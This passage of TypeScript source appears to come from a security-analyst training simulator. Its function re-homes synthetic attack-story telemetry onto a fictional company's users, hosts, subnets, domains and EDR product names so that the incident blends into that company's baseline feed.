 * `vary`: the variation layer's inputs (variation.ts). `seed` makes this render's attacker infrastructure
 * deterministic (a Team session passes its own seed, so every member sees one session and two sessions
 * differ); without one, a live rnd (Math.random) draws fresh addresses every shift, and a seeded rnd (tests,
 * collectors) gets a fixed draw that never consumes the caller's stream. `usedIps` is shared by the
 * storylines of one session so two of them never share an attacker address.
 */
export function instantiateStory(s: AttackStory, companyPool: TelemetryEvent[], companyEdr?: string, companyId?: string, rnd: () => number = Math.random,
  vary: { seed?: string; usedIps?: Set<string>; usedDomains?: Set<string>; artifacts?: boolean; usedNames?: Set<string>;
    /** Tests and staff tools: this render's variation maps (old value → new value). */
    onVariation?: (v: RenderVariation) => void } = {}): AttackStory {
  const targetNs = edrNsOfVendor(companyEdr);
  // R7: a spray / brute-force story carries its failure burst as rows, the sprayed accounts drawn
  // from this company's people (authBursts.ts), before people and hosts are re-homed below.
  s = { ...s, events: withAuthBurst(s.id, s.events, companyPool) };
  // Before any vendor reshape drops the authored keys: a hash-only alert names its file; one
  // client IP keeps one place / network owner and one login flow keeps one session id across rows.
  s = { ...s, events: threadIdentityContext(threadFilesByHash(s.events)) };
  if (companyEdr) {
    s = {
      ...s,
      events: s.events.map(e =>
        e.source === "edr" && e.vendor && e.vendor !== companyEdr ? withVendorThreatName({ ...e, vendor: companyEdr }) : e
      ),
    };
  }

  // L-03 (upgraded to CRITICAL): route the attack chain through the SAME company
  // adaptation the baseline already gets, and do it ALWAYS (not 50% of the time).
  // Otherwise the attack betrays itself in three more ways beyond the vendor: on a
  // SentinelOne shop every CrowdStrike event IS the attack; the one hostname that
  // doesn't match the asset pool is the attack; the one email domain that isn't the
  // company's is the attack. Swap victim→company roster, hostnames→company assets,
  // and the internal domain→the company's, so the incident reads as native.
  const roster: string[] = [];  const rSeen = new Set<string>();
  const hostPool: string[] = []; const hSeen = new Set<string>();
  const domainCount = new Map<string, number>();
  for (const e of companyPool) {
    const u = e.user_email;
    if (isRehomeablePerson(u) && !rSeen.has(u)) { rSeen.add(u); roster.push(u); }
    if (u && u.includes("@")) { const d = u.split("@")[1]; domainCount.set(d, (domainCount.get(d) ?? 0) + 1); }
    const h = e.hostname;
    if (h && !hSeen.has(h)) { hSeen.add(h); hostPool.push(h); }
  }
  let companyDomain = [...domainCount.entries()].sort((a, b) => b[1] - a[1])[0]?.[0];

  // R-01 (CRITICAL): host + IP were never made company-specific - the shared benign
  // pool overlaps across companies, so the same WS-OPS-2214 / 10.10.55.19 opened in
  // the EDR console for all five, and a QuantumBank attack read as a NexaCorp London
  // workstation the analyst could not correlate to the feed. Draw hosts, the internal
  // subnet and the domain from the per-company asset registry, which mirrors the
  // conventions the SIEM feed uses - so the console shows the same host + IP as the
  // feed. Registry wins over the benign-pool inference when the company is known.
  const assets = companyId ? COMPANY_ASSETS[companyId] : undefined;
  const registryHostPool = assets ? assets.hosts : hostPool;
  if (assets) companyDomain = assets.domain;

  const pairs: [string, string][] = [];

  // Victim identity → a company roster user, in every form it appears (full email,
  // dotted name, squashed name). Longest-first so the email is replaced before the
  // bare username substring.
  const counts = new Map<string, number>();
  for (const e of s.events) if (isRehomeablePerson(e.user_email)) counts.set(e.user_email, (counts.get(e.user_email) ?? 0) + 1);
  const victim = [...counts.entries()].sort((a, b) => b[1] - a[1])[0]?.[0];
  // Role-aware: when the victim does admin work (SSH / sudo / Linux servers, an admin
  // account), the replacement is someone whose job is IT - not a truck driver.
  const adminStory = (victim ? /(^|[-._])(admin|adm|it|ops|sysadmin|root)([-._@]|$)/i.test(victim) : false) ||
    s.events.some(e => e.user_email === victim && (e.source === "linux_audit" || /sudo|ssh|priv/i.test(e.event_type)));
  const titleOf = new Map<string, string>();
  for (const e of companyPool) {
    const t = e.user_title ?? (e.user as { title?: string } | undefined)?.title;
    if (e.user_email && t && !titleOf.has(e.user_email)) titleOf.set(e.user_email, t);
  }
  const IT_TITLE = /admin|engineer|devops|it\b|sysadmin|infrastructure|sre|security|network|platform|operations/i;
  const itRoster = roster.filter(u => IT_TITLE.test(titleOf.get(u) ?? "") || /(^|[-._])(admin|it|ops)([-._@]|$)/i.test(u));
  const allCandidates = adminStory && itRoster.length ? itRoster : roster;
  // Never someone the story already names as a second person: the victim would mail themselves.
  const others = new Set(s.events.map(e => e.user_email?.split("@")[0]).filter(u => u && u !== victim?.split("@")[0]));
  const fresh = allCandidates.filter(c => !others.has(c.split("@")[0]));
  const candidates = fresh.length ? fresh : allCandidates;
  // A story that needs a job draws the person from that job's seats, with the machine they sit at.
  // The victim's desk keeps its OS: a Windows story at a Mac shop sits at one of its Windows desks
  // (osSeats), a Linux coding-agent story at a developer seat on a Linux laptop.
  const victimDesk = victim ? s.events.find(e => e.user_email === victim && e.hostname && !e.hostname.includes(".")
    && !storyServerName(e.hostname, s.events) && storyHostOs(e.hostname, s.events))?.hostname : undefined;
  const victimOs = victimDesk && assets?.hostOs ? storyHostOs(victimDesk, s.events) : undefined;
  let seats = (s.seat && assets?.seats?.[s.seat]) || [];
  if (victimOs) {
    const fit = seats.filter(x => companyHostOs(companyId, x.host) === victimOs);
    if (fit.length) seats = fit;
    else if (!seats.length && assets?.osSeats?.[victimOs]) seats = assets.osSeats[victimOs]!;
  }
  const draw = rnd();
  const seat = seats.length ? seats[Math.floor(draw * seats.length)] : undefined;
  const replacement = seat ? `${seat.user}@${assets!.domain}` : candidates.length ? candidates[Math.floor(draw * candidates.length)] : undefined;
  if (victim && replacement && victim !== replacement) {
    const on = victim.split("@")[0], nn = replacement.split("@")[0];
    pairs.push([victim, replacement], [on, nn], [on.replace(/\./g, ""), nn.replace(/\./g, "")]);
    // …and the victim's NAME ("Tomer Ravid" in a displayName field, "a converter Tomer
    // uses" in prose) - otherwise the text names a different person than the row's user.
    const surname = on.split(/[._]/).pop() ?? "";
    if (/^[a-z'-]{3,}$/i.test(surname)) {
      const re = new RegExp(`\\b([A-Z][a-z]{2,}) (${surname.charAt(0).toUpperCase()}${surname.slice(1)})\\b`);
      let full: RegExpMatchArray | null = null;
      for (const e of s.events) { full = JSON.stringify([e.description, e.raw, e.user]).match(re); if (full) break; }
      if (full) {
        const newName = nn.split(/[._]/).filter(Boolean).map(w => w.charAt(0).toUpperCase() + w.slice(1)).join(" ");
        pairs.push([full[0], newName], [full[1], nn]);
      }
    }
  }

  // One VPN gateway name per company (QA 2026-11-12): a story's gateway (VPN-GW-01, vpn-gw-01) is the gateway
  // the company's own remote-access rows name.
  const gwOf = (e: TelemetryEvent) => (e.source === "vpn" ? String(e.raw?.["gp.gateway"] ?? e.raw?.["observer.name"] ?? "") : "");
  const gwCount = new Map<string, number>();
  for (const e of companyPool) { const g = gwOf(e); if (g) gwCount.set(g, (gwCount.get(g) ?? 0) + 1); }
  const companyGw = [...gwCount.entries()].sort((a, b) => b[1] - a[1])[0]?.[0];
  if (companyGw) for (const g of new Set(s.events.map(gwOf).filter(Boolean))) if (g !== companyGw && !gwCount.has(g)) pairs.push([g, companyGw]);

  // Internal email domain → the company's (catches any other internal identity that
  // still carried the story's baked-in domain, e.g. cryotech.com on a MedCore feed).
  const victimDomain = victim?.includes("@") ? victim.split("@")[1] : undefined;
  if (victimDomain && companyDomain && victimDomain !== companyDomain) pairs.push([victimDomain, companyDomain]);

  // Every OTHER tenant's identity → this company's: stories were authored for one company
  // (mostly NexaCorp), and its brand in a lure, its look-alike domain (nexacorp-portal.ru),
  // its SharePoint tenant, its realm in a VPN group all leaked into another tenant's feed.
  // A look-alike domain must impersonate the company actually under attack.
  /** A second person of the story renamed to one of this company's people: their machine is that person's desk. */
  const renamedTo = new Map<string, string>();
  if (companyId && COMPANY_ASSETS[companyId]) {
    pairs.push(...otherTenantPairs(companyId), [AUTHORED_AWS_ACCOUNT, makeCtx(companyId).tenant.awsAccountId]);
    const homeRegion = s.awsHomeRegionHosts ? makeCtx(companyId).tenant.awsRegion : undefined;
    if (homeRegion && homeRegion !== "us-east-1") pairs.push([".us-east-1.amazonaws.com", `.${homeRegion}.amazonaws.com`]);
    // A person from another company's roster (a second identity in a story written for that
    // company) becomes a person of this company: only the victim swap above used to rename anyone.
    const own = new Set(COMPANY_ASSETS[companyId].roster.map(r => r.name));
    const foreign = new Set(Object.entries(COMPANY_ASSETS).filter(([c]) => c !== companyId).flatMap(([, a]) => a.roster.map(r => r.name)));
    const taken = new Set([replacement?.split("@")[0]]);
    // The row's user, and a person a record names in its own fields (a ticket's requested_by, an
    // approver): "m.levi@nexacorp.com" on a RocketStack change ticket named another company's person.
    const foreignMail = new RegExp(`\\b([a-z][a-z0-9.-]*)@(${Object.entries(COMPANY_ASSETS).filter(([c]) => c !== companyId).map(([, a]) => a.domain.replace(/\./g, "\\.")).join("|")})\\b`, "gi");
    const named = (e: TelemetryEvent) => [e.user_email, ...[...JSON.stringify(e.raw ?? {}).matchAll(foreignMail)].map(m => m[0])];
    for (const e of s.events) for (const mail of named(e)) {
      const local = mail?.split("@")[0];
      if (!mail || !local || mail === victim || own.has(local) || !foreign.has(local) || !isRehomeablePerson(mail) || taken.has(local)) continue;
      taken.add(local);
      const free = COMPANY_ASSETS[companyId].roster.map(r => r.name).filter(n => !taken.has(n));
      if (!free.length) continue;
      const name = free[Math.abs(local.length * 31 + local.charCodeAt(0)) % free.length];
      taken.add(name);
      pairs.push([mail, `${name}@${COMPANY_ASSETS[companyId].domain}`], [local, name]);
      renamedTo.set(mail, `${name}@${COMPANY_ASSETS[companyId].domain}`);
    }
  }

  // Story hostnames → the company's asset pool, ROLE-AWARE (P0-4, 2026-09-27 live
  // playtest). The old pick hashed every story host into the whole registry, so a
  // domain controller could land on a Finance workstation (4720/4728 "logged on
  // WS-FIN-2847") and containment was aimed at the wrong machine. Now:
  //   • a domain controller maps to the company's DC,
  //   • a server maps to a company server (registry first, then the pool's servers),
  //   • a workstation maps to a company workstation - the victim's workstation to one
  //     the replacement victim actually uses in the feed (or one nobody else owns), so
  //     a story never borrows another employee's desk.
  // Deterministic per distinct host, and no two story hosts collide onto one asset.
  // Company machines only: a fully-qualified name on a cloud row (nexacorp.sharepoint.com,
  // graph.microsoft.com) is a service, not a workstation - mapping it onto WS-SALES-1876
  // rewrote a SharePoint site URL into a hostname.
  const storyHosts = [...new Set(s.events.map(e => e.hostname).filter((h): h is string => !!h && !h.includes(".")))];
  const hostMap = new Map<string, string>();
  const hostHash = (h: string) => { let x = 2166136261; for (let i = 0; i < h.length; i++) { x ^= h.charCodeAt(i); x = Math.imul(x, 16777619); } return Math.abs(x); };
  const isDcName = (h: string) => /(^|[^a-z0-9])dc[-_]?\d*([^a-z]|$)/i.test(h);
  const isDcHost = (h: string) => (assets && h === assets.dc) || isDcName(h);
  // A machine the story shows running Linux (auditd, unix paths) is a server, never a workstation.
  // A Mac also runs /usr/bin binaries (osascript, curl) - a host any row shows as macOS is a laptop, not a server.
  const macHosts = new Set(s.events.filter(e => e.hostname && (/darwin|^mac/i.test(String(e.raw?.["host.os.family"] ?? e.raw?.["crowdstrike.event_platform"] ?? "")) || /^\/(Applications|Users|Volumes|System|Library)\//.test(e.process?.path ?? e.file?.path ?? ""))).map(e => e.hostname!));
  const linuxHosts = new Set(s.events.filter(e => e.hostname && !macHosts.has(e.hostname) && (e.source === "linux_audit" || /^\/(usr|bin|sbin|etc|home|opt|var|tmp)\//.test(e.process?.path ?? ""))).map(e => e.hostname!));
  const isServerHost = (h: string) => !isDcHost(h) && (
    (assets ? h === assets.fileServer : false) ||
    /^(srv|svr|server|prod|db|web|app|sql|k8s|nix|lnx|linux|ubuntu|rhel|centos|debian|ip-\d)[-_]/i.test(h) ||
    /[-_](srv|sql|fs|file|files|app|web|db|exch|adm|jmp|jump|emr|erp|wms|sap|linux|lnx|backup|bkp|bak|nas)[-_]?\d*$/i.test(h) ||
    // A Linux laptop (a developer's Ubuntu machine) is still a person's machine.
    (linuxHosts.has(h) && !WORKSTATION_NAME.test(h)) ||
    /[-_](srv|sql|fs|file|files|app|web|db|emr|erp|wms|sap|linux|lnx)\d*[-_]/i.test(h)
  );
  // Who works on each pool host (most frequent human user) - used to keep a story
  // off another employee's workstation.
  const ownerCount = new Map<string, Map<string, number>>();
  for (const e of companyPool) {
    if (!e.hostname || !e.user_email || isNonHumanAccount(e.user_email)) continue;
    const m = ownerCount.get(e.hostname) ?? new Map<string, number>();
    m.set(e.user_email, (m.get(e.user_email) ?? 0) + 1);
    ownerCount.set(e.hostname, m);
  }
  const ownerOf = (h: string) => { const m = ownerCount.get(h); return m ? [...m.entries()].sort((a, b) => b[1] - a[1])[0]?.[0] : undefined; };
  /** The desk a person works at in the company's own feed (the host their rows name most): one person, one machine (QA 2026-11-12). */
  const primaryDeskOf = (user: string) => {
    let best: string | undefined, n = 0;
    for (const [h, m] of ownerCount) { const c = m.get(user) ?? 0; if (c > n && WORKSTATION_NAME.test(h)) { best = h; n = c; } }
    return best;
  };
  const assetHosts = [...new Set([...registryHostPool, ...hostPool])];
  const dcTargets = [...new Set([...(assets ? [assets.dc] : []), ...assetHosts.filter(isDcHost)])];
  const serverTargets = [...new Set([...registryHostPool.filter(isServerHost), ...hostPool.filter(isServerHost)])];
  const workstationTargets = registryHostPool.filter(h => !isDcHost(h) && !isServerHost(h));
  const poolLinux = new Set(companyPool.filter(e => e.hostname && e.source === "linux_audit").map(e => e.hostname!));
  const used = new Set<string>();
  const pickFrom = (cands: string[], h: string, allowReuse = false): string | undefined => {
    if (cands.length === 0) return undefined;
    const start = hostHash(h) % cands.length;
    for (let k = 0; k < cands.length; k++) { const c = cands[(start + k) % cands.length]; if (!used.has(c)) return c; }
    return allowReuse ? cands[start] : undefined;
  };
  const storyHostUsers = new Map<string, Set<string>>();
  // A network or remote desktop logon (4624 type 3 / 10) names who connected to the machine, not who sits at it: an
  // IT technician's RDP session to a user's desktop made that desktop "the technician's", and re-homing then put the
  // technician's session on the technician's own desk (lat-local-admin-reuse lla04).
  for (const e of s.events) if (e.hostname && e.user_email && !isRemoteLogon(e)) {
    const set = storyHostUsers.get(e.hostname) ?? new Set<string>();
    set.add(e.user_email); storyHostUsers.set(e.hostname, set);
  }
  // The drawn person's machines are placed first: their own desk is theirs before another row (a twin's
  // developer, a second victim) can take it (one person, one desk; QA 2026-11-12).
  const victimFirst = [...storyHosts].sort((a, b) => Number(!!(victim && storyHostUsers.get(b)?.has(victim))) - Number(!!(victim && storyHostUsers.get(a)?.has(victim))));
  victimFirst.forEach((h) => {
    let t: string | undefined;
    if (s.ownServers && isServerHost(h)) {
      t = assets?.serverPrefix ? h.replace(/^SRV-NXC(?=-)/, assets.serverPrefix) : h;
    } else if (isDcHost(h)) {
      // The company's primary DC first (it is where the feed's own domain events live).
      t = dcTargets.find(c => !used.has(c)) ?? dcTargets[0];
    } else if (isServerHost(h)) {
      // Role- and OS-aware: a Windows file server never lands on the Linux box, the K8s node or
      // the Exchange server; a story's database server prefers the company's database server.
      const storyOs = serverOs(h, s.events);
      const role = serverRole(h);
      const fits = (c: string) => {
        const cOs = assets?.hostOs?.[c] ?? (poolLinux.has(c) || LINUX_NAME.test(c) ? "linux" : "windows");
        if (storyOs && storyOs !== cOs) return false;
        const cRole = serverRole(c);
        return !SPECIALISED.has(cRole ?? "") || cRole === role;
      };
      // A role the endpoint registry may lack (an AD FS farm) is looked up in the company's
      // infrastructure too, so the story lands on the company's own server, not a generic name.
      const infraServers = (assets?.infra ?? []).filter(c => !c.includes("."));
      const sameRole = [...serverTargets, ...infraServers].filter(c => fits(c) && role && serverRole(c) === role);
      t = pickFrom(sameRole, h) ?? (role && KEEP_IF_ABSENT.has(role) ? h : undefined) ?? pickFrom(serverTargets.filter(fits), h)
        ?? pickFrom(serverTargets, h)
        // A company with no directory: the server its registry lists in that slot is an ordinary server.
        ?? pickFrom(dcTargets.filter(c => !isDcName(c)), h)
        ?? pickFrom(workstationTargets.length ? [] : registryHostPool, h, true);
    } else if (seat && victim && storyHostUsers.get(h)?.has(victim)) {
      t = seat.host;
    } else {
      const users = storyHostUsers.get(h);
      const victimHost = !!(victim && users?.has(victim));
      // The story's second person, renamed to one of this company's people, sits at that person's own desk too
      // (QA: core-dll-sideload put m.huber at l.brunner's WKS-QB-020 while her own rows name LAP-QB-4471).
      const renamed = !victimHost && users?.size === 1 ? renamedTo.get([...users][0]) : undefined;
      const newUser = victimHost ? replacement : renamed;
      // Same OS as the story shows (a company with an OS registry): a Windows desk never becomes a MacBook.
      const deskOs = assets?.hostOs ? storyHostOs(h, s.events) : undefined;
      const sameOs = deskOs ? workstationTargets.filter(w => companyHostOs(companyId, w) === deskOs) : [];
      const desks = sameOs.length ? sameOs : workstationTargets;
      // The person's own desk, even one the company's host registry does not list (their own rows name it), when its OS fits.
      const own = newUser ? primaryDeskOf(newUser) : undefined;
      const primary = own && (desks.includes(own) || !deskOs || companyHostOs(companyId, own) === deskOs) ? own : undefined;
      const owned = newUser ? [...(primary && desks.includes(primary) ? [primary] : []), ...desks.filter(w => w !== primary && ownerOf(w) === newUser)] : [];
      const unowned = desks.filter(w => !ownerOf(w));
      const notOthers = desks.filter(w => { const o = ownerOf(w); return !o || (users?.has(o) ?? false) || o === newUser; });
      t = (primary && !used.has(primary) ? primary : undefined)
        ?? pickFrom(owned, h) ?? pickFrom(unowned, h) ?? pickFrom(notOthers, h) ?? pickFrom(desks, h, true);
    }
    if (!t) t = registryHostPool.length ? registryHostPool[hostHash(h) % registryHostPool.length] : h;
    // TSA-067: the machine keeps the OS the story shows it running, against the company's inventory. A host whose
    // rows run Windows processes (cmd.exe, powershell.exe, a C:\ image) never lands on a host the inventory
    // records as Linux or macOS, and a Linux or Mac host never lands on a Windows one: another company host of
    // the same OS and role is drawn instead. A server role the company has no machine of that OS for keeps the
    // story's own server (renamed to the company's server prefix), which the inventory does not list and so
    // cannot contradict; a desk falls back to any company desk of that OS (osSeats included).
    const needOs = assets?.hostOs && !(s.ownServers && isServerHost(h)) ? storyHostOs(h, s.events) : undefined;
    if (needOs && companyHostOs(companyId, t) !== needOs) {
      const sameOs = (c: string) => companyHostOs(companyId, c) === needOs && !used.has(c);
      const serverRole = isDcHost(h) || isServerHost(h);
      const deskCands = [...new Set([...workstationTargets, ...Object.values(assets!.osSeats ?? {}).flat().map(x => x.host)])].filter(sameOs);
      const srvCands = [...new Set([...serverTargets, ...(assets!.infra ?? []).filter(c => !c.includes("."))])].filter(c => !isDcHost(c) && sameOs(c));
      const own = assets!.serverPrefix ? h.replace(/^SRV-NXC(?=-)/, assets!.serverPrefix) : h;
      t = serverRole ? (pickFrom(srvCands, h) ?? (companyHostOs(companyId, own) === needOs ? own : t))
        : (pickFrom(deskCands, h) ?? t);
    }
    used.add(t);
    if (t !== h) { hostMap.set(h, t); pairs.push([h, t]); }
  });

  // A file server or mail server a story names only inside text (a share path, a service name, a Received
  // header) is the company's own: one name per server (QA 2026-11-12, SRV-FILE01 / FS02 / FILES01 in one feed).
  if (assets) {
    const blob = JSON.stringify(s.events);
    const exchange = [...new Set(companyPool.map(e => e.hostname).filter((h): h is string => !!h && /exch/i.test(h)))][0];
    // An AD FS farm (SRV-ADFS01) is an authentication server, never the file server.
    const roleTarget = (tok: string) => /adfs/i.test(tok) ? undefined : /exch/i.test(tok) ? exchange : /file|(^|-)fs(-|\d)/i.test(tok) ? assets.fileServer : undefined;
    // Longest first, so SRV-FS-013 is renamed before SRV-FS-01 could match inside it. A file server also goes by
    // FS-<role>-NN (FS-ENG-01) or a VM inventory name (FS-PROD-03): the company's own file server either way.
    const SERVER_TOKEN = /\b(?:SRV-[A-Z0-9-]*(?:FILE|FILES|FS|EXCH|EXCHANGE)[A-Z0-9-]*|FS-[A-Z]+-\d{2,3})\b/g;
    for (const tok of [...new Set(blob.match(SERVER_TOKEN) ?? [])].sort((a, b) => b.length - a.length)) {
      if (storyHosts.includes(tok) || pairs.some(([f]) => f === tok)) continue;
      const to = hostMap.get(tok) ?? roleTarget(tok);
      if (to && to !== tok) pairs.push([tok, to]);
    }
  }

  // The office network as cloud and SaaS logs see it, and where it is: the company's own, the same address its EDR prints.
  const office = s.officeEgress && assets?.office;
  if (office && office.ip !== s.officeEgress) pairs.push([s.officeEgress!, office.ip], ["United Kingdom", office.country], ["London", office.city]);
  // R3 / iron rule: a story written at NexaCorp names NexaCorp's office egress even when it never says
  // so (officeEgress unset): on another company's feed that address is the company's own egress.
  const nxEgress = COMPANY_ASSETS.nexacorp?.office?.ip;
  const nxSwap = companyId && companyId !== "nexacorp" && assets?.office && nxEgress && !office ? assets.office : undefined;
  if (nxSwap) pairs.push([nxEgress!, nxSwap.ip]);

  // Story INTERNAL IPs → the company's own subnet (R-01). Only RFC1918 addresses are
  // remapped - a public C2/attacker IP is company-agnostic and must stay identical so
  // threat-intel pivots still work. Each distinct private IP keeps its last octet and
  // takes the company's /24, so the host's IP correlates with the feed and two events
  // on the same source IP still share one address in the console.
  const ipMap = new Map<string, string>();
  if (office && office.ip !== s.officeEgress) ipMap.set(s.officeEgress!, office.ip);
  if (companyId && companyId !== "nexacorp" && assets?.office && nxEgress && !office) ipMap.set(nxEgress, assets.office.ip);
  if (assets) {
    const isPrivate = (ip: string) => /^(10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.)/.test(ip);
    // A company host's own address - the one its noise in the feed already shows (most
    // frequent outbound source), else a stable one from its name (WS-NURS-044 → .44).
    // A story IP that belonged to a story host takes the address of the company host it
    // was mapped onto: one host, one IP across the story AND the noise around it.
    const HOSTISH = new Set(["edr", "sysmon", "av", "windows_security", "linux_audit", "firewall", "proxy", "dns"]);
    const inbound = (e: TelemetryEvent) => (e.network as { direction?: string } | undefined)?.direction === "inbound" || /inbound/i.test(String(e.raw?.["network.direction"] ?? ""));
    const poolCounts = new Map<string, Map<string, number>>();
    for (const e of companyPool) {
      if (!e.hostname || !e.src_ip || !isPrivate(e.src_ip) || !HOSTISH.has(e.source) || inbound(e) || isPeerAddressedRecord(e)) continue;
      const m = poolCounts.get(e.hostname) ?? new Map<string, number>();
      m.set(e.src_ip, (m.get(e.src_ip) ?? 0) + 1); poolCounts.set(e.hostname, m);
    }
    // Every address moves in one step: A→B then B→C must not chain (a story whose footprint desk lands on the company
    // host that owns another story address renamed the 4624 IpAddress twice while the row's src_ip moved once).
    // Each pair goes through a private-use marker, shorter than any address, so all addresses are parked first.
    let ipSlot = 0;
    const ipPair = (from: string, to: string) => { const mark = `\u0003${ipSlot++}\u0003`; pairs.push([from, mark], [mark, to]); };
    const taken = new Map<string, string>();   // ip → host that owns it
    const hostIp = new Map<string, string>();
    for (const [h, m] of poolCounts) { const ip = [...m].sort((x, y) => y[1] - x[1])[0][0]; hostIp.set(h, ip); if (!taken.has(ip)) taken.set(ip, h); }
    const free = (seed: number) => { for (let i = 0; i < 254; i++) { const ip = `${assets.subnet}.${((seed + i) % 250) + 3}`; if (!taken.has(ip)) return ip; } return `${assets.subnet}.${(seed % 250) + 3}`; };
    const canonicalIp = (host: string): string => {
      const known = hostIp.get(host);
      if (known) return known;
      // An EC2 private DNS name (ip-10-0-14-73.eu-west-1.compute.internal) IS its address:
      // keep the two together, never renumber the node onto the office /24.
      const ec2 = /^ip-(\d{1,3})-(\d{1,3})-(\d{1,3})-(\d{1,3})\.[a-z0-9.-]+\.internal$/i.exec(host);
      if (ec2) { const ip = ec2.slice(1, 5).join("."); hostIp.set(host, ip); taken.set(ip, host); return ip; }
      const n = Number(/(\d+)(?!.*\d)/.exec(host)?.[1] ?? NaN);
      const byName = Number.isFinite(n) && n >= 2 && n <= 254 ? `${assets.subnet}.${n}` : undefined;
      const ip = byName && !taken.has(byName) ? byName : free(hostHash(host));
      hostIp.set(host, ip); taken.set(ip, host);
      return ip;
    };
    for (const e of s.events) {
      // A logon or share record's IpAddress is the client, never the computer that logged it.
      // A SIEM alert about a host carries that host's own address as host.ip (the emitter draws one when the
      // pack names none): it is the host's address like any host telemetry, so it takes the company's (R3).
      const selfAddressed = (e.source === "siem" || e.source === "soar") && e.raw?.["host.ip"] === e.src_ip;
      if (!e.hostname || !e.src_ip || !isPrivate(e.src_ip) || !(HOSTISH.has(e.source) || selfAddressed) || inbound(e) || isPeerAddressedRecord(e) || ipMap.has(e.src_ip)) continue;
      const target = hostMap.get(e.hostname) ?? e.hostname;
      const t = canonicalIp(target);
      ipMap.set(e.src_ip, t);
      if (t !== e.src_ip) ipPair(e.src_ip, t);
    }
    // Any other internal address (a server it reached, a peer): the company's /24, last
    // octet kept - never landing on an address another host already owns.
    const remapIp = (ip?: string) => {
      if (!ip || !isPrivate(ip) || ipMap.has(ip)) return;
      const octet = Math.min(254, Math.max(1, Number(ip.split(".")[3]) || 10));
      // The authored remote-access pool (10.10.200.0/24, NexaCorp's GlobalProtect range in the feed) stays a VPN
      // pool on every company (<first two octets of its subnet>.200.x), never folded into the office /24: a story
      // that says "an address in the VPN pool" rendered 10.10.20.57, a desk address.
      const vpnPool = /^10\.10\.200\./.test(ip);
      let t = vpnPool ? `${assets.subnet.split(".").slice(0, 2).join(".")}.200.${octet}` : `${assets.subnet}.${octet}`;
      if (!vpnPool && taken.has(t)) t = free(octet);
      taken.set(t, `ip:${ip}`);
      ipMap.set(ip, t);
      if (t !== ip) ipPair(ip, t);
    };
    for (const e of s.events) { remapIp(e.src_ip); remapIp(e.dst_ip); }
  }

  // NetBIOS/realm domain forms (NEXACORP\\user) survive the email-domain swap and
  // still name the origin company, so map every origin DOMAIN\\user token to the
  // company's short name.
  //
  // E-01 fix: the old scan ran a "(word)\\" regex over JSON.stringify(process/raw),
  // where a Windows path's single backslash serialises to "\\" - so it matched EVERY
  // path segment (Users\, Downloads\, Google\, Chrome\, the Adobe folder ARM\, even
  // the username) and rewrote each to the company name, corrupting 62% of
  // investigations. Constraining to "uppercase word" was not enough - legitimate path
  // folders are upper-cased too (ProgramData\Adobe\ARM\, C:\WINDOWS\). The reliable
  // signal is WHERE the token lives: a NetBIOS domain only ever appears in an
  // IDENTITY field (process.user, a *DomainName / *UserName / AccountName raw key),
  // never inside a filesystem path. So we scan ONLY those fields - a path is never
  // read - and take the DOMAIN part of a DOMAIN\<lowercase-user> token (real
  // usernames are lowercase: l.ferreira, svc-backup - which also skips
  // NT AUTHORITY\SYSTEM and BUILTIN\Administrators), plus any bare realm value in a
  // *DomainName field. Known system principals are never treated as a company.
  const SYSTEM_REALMS = new Set(["NT AUTHORITY", "AUTHORITY", "BUILTIN", "NT SERVICE", "SERVICE", "WORKGROUP", "LOCAL", "NT VIRTUAL MACHINE"]);
  const IDENTITY_KEY = /(user\.?name|SubjectUserName|TargetUserName|AccountName|SamAccountName|DomainName|LogonDomain|srcuser|dstuser|source\.user)/i;
  // The tenant's real NetBIOS realm (QBANK, not QUANTUMBANK) - the one its native records use.
  const companyNetbios = companyId ? companyNetbiosOf(companyId) : (companyDomain?.split(".")[0] ?? "").toUpperCase();
  if (companyNetbios) {
    const storyNetbios = new Set<string>();
    // A local account's realm is its computer (WS-FIN-2847\Administrator, TargetDomainName WS-FIN-2847): a host,
    // re-homed with the hosts, never the company's domain.
    const storyHosts = new Set(s.events.flatMap(e => e.hostname ? [e.hostname.split(".")[0].toUpperCase()] : []));
    const isRealm = (t: string) => !SYSTEM_REALMS.has(t.toUpperCase()) && !storyHosts.has(t.toUpperCase());
    const harvest = (v: unknown, wholeIsDomain: boolean) => {
      if (typeof v !== "string" || !v.trim()) return;
      // DOMAIN\<lowercase user> anywhere in the value → take the DOMAIN.
      for (const m of v.matchAll(/([A-Za-z][A-Za-z0-9-]{1,})\\{1,2}(?=[a-z])/g)) {
        if (isRealm(m[1])) storyNetbios.add(m[1]);
      }
      // A *DomainName field's whole value is the realm (e.g. "NEXACORP"); accept it
      // when it looks like a NetBIOS name (no dot → not a DNS/email domain).
      if (wholeIsDomain) {
        const t = v.trim();
        if (/^[A-Za-z][A-Za-z0-9-]{1,}$/.test(t) && isRealm(t)) storyNetbios.add(t);
      }
    };
    for (const e of s.events) {
      harvest(e.process?.user, false);
      for (const [k, val] of Object.entries(e.raw ?? {})) if (IDENTITY_KEY.test(k)) harvest(val, /DomainName$/i.test(k));
    }
    for (const nb of storyNetbios) if (nb.toUpperCase() !== companyNetbios) {
      pairs.push([nb, nb === nb.toLowerCase() ? companyNetbios.toLowerCase() : companyNetbios]);
    }
  }

  // EDR product names in prose / raw values → the company's own EDR (skip the ones
  // that ARE the company's product). Longest-first ordering (below) means
  // "Microsoft Defender for Endpoint" is replaced before the bare "Defender".
  if (companyEdr) {
    const cl = companyEdr.toLowerCase();
    for (const nm of EDR_PRODUCT_NAMES) {
      const nl = nm.toLowerCase();
      if (cl.includes(nl) || nl.includes(cl)) continue;   // never rewrite the company's own product
      pairs.push([nm, companyEdr]);
    }
    // ...but a registry key or install folder keeps its name: it is Windows, not the product. The
    // marker is restored last (shortest pair) so no product pair can reach the path in between.
    if (!/defender/i.test(companyEdr)) pairs.push(["\\Windows Defender", "\\Windows\u0001"], ["\u0001", " Defender"]);
    // Microsoft's other Defender products are not the endpoint agent: an identity, mail, cloud or SaaS alert keeps
    // its product's name ("Defender for Identity raised ..." never reads "SentinelOne Singularity for Identity").
    // Each is parked behind a two-character private-use marker before the bare "Defender" pair runs, and restored last.
    if (!/defender/i.test(companyEdr)) {
      // With and without "Microsoft " (a bare "Defender for Cloud" is as long as "Microsoft Defender" and would tie).
      ["Defender for Identity", "Defender for Office 365", "Defender for Cloud Apps", "Defender for Cloud", "Defender for IoT", "Defender XDR"]
        .flatMap(name => [`Microsoft ${name}`, name])
        .forEach((name, i) => { const mark = String.fromCharCode(0xE000 + i).repeat(2); pairs.push([name, mark], [mark, name]); });
    }
  }

  const clean = pairs.filter(([f, t]) => f && t && f !== t).sort((a, b) => b[0].length - a[0].length);
